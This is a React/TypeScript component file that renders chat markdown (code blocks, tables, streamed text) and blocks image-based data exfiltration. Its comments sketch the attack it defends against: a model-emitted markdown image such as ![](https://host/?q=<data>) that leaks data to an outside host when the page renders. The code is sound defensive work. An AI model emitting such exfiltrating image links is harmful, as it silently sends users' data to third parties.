import { Fragment, memo, useEffect, useRef, useState } from 'react'
import type { ReactNode, ReactElement, ComponentPropsWithoutRef } from 'react'
import type { Components, Options } from 'react-markdown'
import ReactMarkdown, { defaultUrlTransform } from 'react-markdown'
import remarkGfm from 'remark-gfm'
import rehypeHighlight from 'rehype-highlight'
import * as Icon from '../Icons.tsx'
import { useT } from '../../lib/i18n.tsx'
import TableExport from '../blocks/TableExport.tsx'
import { tableFromElement } from '../../lib/tableExport.ts'
import { safeMessageMarkdown } from './safeMessageMarkdown.ts'
import { splitStableMarkdown } from './streamChunks.ts'
import { commitFade, fadePlugin, newFadeState } from './streamFade.ts'
import { streamMotionOn } from '../../lib/streamPrefs.ts'
import { holdBackPartialMark, remarkCitationMarks } from './citationMarks.ts'
import { CiteMark, UncMark } from './SourcePopover.tsx'
import { imageVerdict, isInlineDataImage, useEgressPolicy } from '../../lib/egressPolicy.ts'

// Plugin lists are module constants so a memoised segment re-renders only when
// its own text changes (a fresh array per render would defeat memo).
const REMARK = [remarkGfm, remarkCitationMarks]
const REHYPE_FINAL = [rehypeHighlight]
const REHYPE_NONE: Options['rehypePlugins'] = []

// Flattens a React node tree to plain text: after rehype-highlight the code is
// nested in <span> tokens, and copy needs the raw source back.
function nodeToText(node: ReactNode): string {
  if (node == null || node === false) return ''
  if (typeof node === 'string' || typeof node === 'number') return String(node)
  if (Array.isArray(node)) return node.map(nodeToText).join('')
  // a React element (the highlighted <span> tokens); any other object has no text
  const el = node as ReactElement<{ children?: ReactNode }>
  if (el.props) return nodeToText(el.props.children)
  return ''
}

// `language-xxx` from react-markdown's class on the <code> of a fenced block.
function langFromClass(className: string | undefined): string {
  const m = /language-([\w+-]+)/.exec(className || '')
  return m ? m[1]! : ''
}

const WrapIcon = ({ size = 15 }: { size?: number }) => (
  <svg width={size} height={size} viewBox="0 0 24 24" fill="none" stroke="currentColor" strokeWidth="1.8" strokeLinecap="round" strokeLinejoin="round" aria-hidden>
    <path d="M3 6h18M3 12h15a3 3 0 0 1 0 6h-4M3 18h7" />
    <path d="m16 16-2 2 2 2" />
  </svg>
)

// A fenced code block: language label, a wrap toggle for long lines and a copy
// button over the highlighted code, like an IDE snippet.
function CodeBlock({ children }: { children?: ReactNode }) {
  const t = useT()
  const [done, setDone] = useState(false)
  const [wrap, setWrap] = useState(false)
  const timer = useRef<ReturnType<typeof setTimeout> | undefined>(undefined)
  useEffect(() => () => clearTimeout(timer.current), [])
  const codeEl = (Array.isArray(children) ? children[0] : children) as ReactElement<{ className?: string }> | null | undefined
  const lang = langFromClass(codeEl?.props?.className)
  const raw = nodeToText(codeEl).replace(/\n$/, '')
  return (
    <div className={`code-block${wrap ? ' code-block--wrap' : ''}`}>
      <div className="code-block-header">
        <span className="code-block-lang">{lang || t('message.codePlain')}</span>
        <span className="code-block-actions">
          <button
            type="button"
            onClick={() => setWrap((w) => !w)}
            className="code-block-copy"
            aria-pressed={wrap}
            aria-label={t('message.codeWrap')}
            title={t('message.codeWrap')}
          >
            <WrapIcon size={14} />
          </button>
          <button
            type="button"
            onClick={() => {
              navigator.clipboard?.writeText(raw)
              setDone(true)
              clearTimeout(timer.current)
              timer.current = setTimeout(() => setDone(false), 1400)
            }}
            className="code-block-copy"
            aria-label={t('message.copyCode')}
            title={t('message.copyCode')}
          >
            {done ? <Icon.Check size={13} /> : <Icon.Copy size={13} />}
            <span aria-hidden>{done ? t('message.copied') : t('message.copy')}</span>
          </button>
        </span>
      </div>
      {/* focusable: a long line scrolls from the keyboard too */}
      <pre tabIndex={0}>{children}</pre>
    </div>
  )
}

// Markdown tables get their own scroll container (wide tables scroll inside
// the bubble, the header stays visible); focusable and named so keyboard
// users can scroll it too.
function MarkdownTable({ node, children, ...rest }: ComponentPropsWithoutRef<'table'> & { node?: unknown }) {
  const t = useT()
  const ref = useRef<HTMLTableElement>(null)
  return (
    <>
      <div className="table-scroll" tabIndex={0} role="region" aria-label={t('message.tableRegion')}>
        <table ref={ref} {...rest}>{children}</table>
      </div>
      <TableExport read={() => (ref.current ? tableFromElement(ref.current) : null)} />
    </>
  )
}

// The image policy (md-exfil T4). A markdown image is a request the browser sends
// with no click, so the model's `![](https://host/?q=<data>)` would leak on
// render. A source the policy does not allow is NEVER an <img>: it is a named,
// non-interactive placeholder with the host (no "load anyway", by design). An
// allowed source renders an <img> that swaps to the same placeholder when the
// load fails (a dead link, or the CSP refusing it).
function BlockedImage({ alt, host }: { alt: string; host: string | null }) {
  const t = useT()
  const shown = alt || t('message.imageAltFallback')
  const label = host ? t('message.imageBlocked', { alt: shown, host }) : t('message.imageBlockedNoHost', { alt: shown })
  return (
    <span className="md-image-blocked" role="img" aria-label={label} title={label}>
      <span aria-hidden>⌧ {shown}{host ? ` · ${host}` : ''}</span>
    </span>
  )
}

function MarkdownImage({ src, alt }: { src?: string; alt?: string; title?: string }) {
  const policy = useEgressPolicy()
  const [failed, setFailed] = useState<string | null>(null)
  const v = imageVerdict(src, policy)
  const text = alt || ''
  if (v.blocked) return <BlockedImage alt={text} host={v.host} />
  if (failed === src) {
    let host: string | null = null
    try {
      host = new URL(src as string, location.href).host || null
    } catch {
      host = null
    }
    return <BlockedImage alt={text} host={host && host !== location.host ? host : null} />
  }
  return <img src={src} alt={text} loading="lazy" decoding="async" referrerPolicy="no-referrer" onError={() => setFailed(src ?? '')} />
}

// react-markdown's default transform empties a data: URL, which would turn an
// inline data:image into a placeholder; a safe raster data: image is
// inert (no request), so it passes. Everything else keeps the default rule.
export const markdownUrlTransform: NonNullable<Options['urlTransform']> = (url, key, node) =>
  key === 'src' && node.tagName === 'img' && isInlineDataImage(url) ? url : defaultUrlTransform(url)

// A link whose content is a blocked image would make the placeholder a hidden
// click target: the reader sees an image-sized thing named after one host and
// navigates to another. Such a link is rendered UNLINKED (just its content, the
// placeholder naming the image host): the destination is attacker-chosen text
// with nothing visible to judge it by, and dropping the anchor loses nothing a
// reader could verify. Plain text links, and links around allowed images, are
// untouched.
type HastNode = { type?: string; tagName?: string; properties?: { src?: unknown }; children?: HastNode[] }
function holdsBlockedImage(n: HastNode | undefined, policy: ReturnType<typeof useEgressPolicy>): boolean {
  if (!n) return false
  if (n.tagName === 'img') return imageVerdict(typeof n.properties?.src === 'string' ? n.properties.src : '', policy).blocked
  return (n.children || []).some((c) => holdsBlockedImage(c, policy))
}

function MarkdownLink({ node, children, ...rest }: ComponentPropsWithoutRef<'a'> & { node?: unknown }) {
  const policy = useEgressPolicy()
  if (holdsBlockedImage(node as HastNode | undefined, policy)) return <>{children}</>
  return <a {...rest}>{children}</a>
}

// one object so every markdown renderer (chat, document page, DS README) applies the same policy
export const MARKDOWN_COMPONENTS: Components = { pre: CodeBlock, table: MarkdownTable, img: MarkdownImage, a: MarkdownLink }
// the chat also renders citation chips and uncertainty marks (the remark plugin emits these two elements)
const COMPONENTS = { ...MARKDOWN_COMPONENTS, 'cite-mark': CiteMark, 'unc-mark': UncMark } as Components

/**
 * Chat markdown — the one renderer for answer prose, tool questions and tool
 * results, so every message path is neutralised by safeMessageMarkdown (raw
 * HTML escaped, script-bearing links turned into "#", code untouched) before
 * ReactMarkdown sees it. Syntax highlighting re-runs over the whole code block on
 * every render, so it is skipped while streaming (O(n²) for nobody's benefit)
 * and applied once the answer is final. Memoised: while one answer streams,
 * only its last segment's text changes, so earlier segments are not re-parsed
 * on every frame. While streaming, an unclosed citation marker at the end is held
 * back so raw `[[S1` syntax never shows.
 */
const MarkdownPiece = memo(function MarkdownPiece({ text, streaming, fade = false }: { text: string; streaming: boolean; fade?: boolean }) {
  // test hook (e2e work counts): a page that installs `__prismRenders` counts the renders of a piece; nothing else sets it
  const counter = (globalThis as { __prismRenders?: { n: number } }).__prismRenders
  if (counter) counter.n++
  // the live tail's new text fades in (streamFade.ts): one span per frame, committed after the DOM is updated so the next frame cuts after it
  const state = useRef(fade ? newFadeState() : null)
  const rehype = fade && state.current ? [fadePlugin(state.current)] : streaming ? REHYPE_NONE : REHYPE_FINAL
  useEffect(() => {
    if (state.current) commitFade(state.current, performance.now())
  })
  return (
    <ReactMarkdown remarkPlugins={REMARK} rehypePlugins={rehype} components={COMPONENTS} urlTransform={markdownUrlTransform}>
      {safeMessageMarkdown(streaming ? holdBackPartialMark(text) : text)}
    </ReactMarkdown>
  )
})

/**
 * While the answer streams, its finished blocks are parsed once (each is a memoised piece keyed by position, so an unchanged block is never
 * re-rendered) and only the block being written is parsed per frame: a long answer no longer costs O(n²). The pieces are siblings, joined by the same newline text node a single parse puts between blocks, so the
 * prose styles (first/last child) and the text content are those of one parse. Final text: one parse with highlighting, as before.
 */
const Markdown = memo(function Markdown({ text, streaming = false }: { text: string; streaming?: boolean }) {
  if (!streaming) return <MarkdownPiece text={text} streaming={false} />
  const { frozen, tail } = splitStableMarkdown(text)
  const fade = streamMotionOn()
  return (
    <>
      {frozen.map((p, i) => (
        <Fragment key={i}>
          <MarkdownPiece text={p} streaming />
          {'\n'}
        </Fragment>
      ))}
      {tail ? <MarkdownPiece key={frozen.length} text={tail} streaming fade={fade} /> : null}
    </>
  )
})

export default Markdown
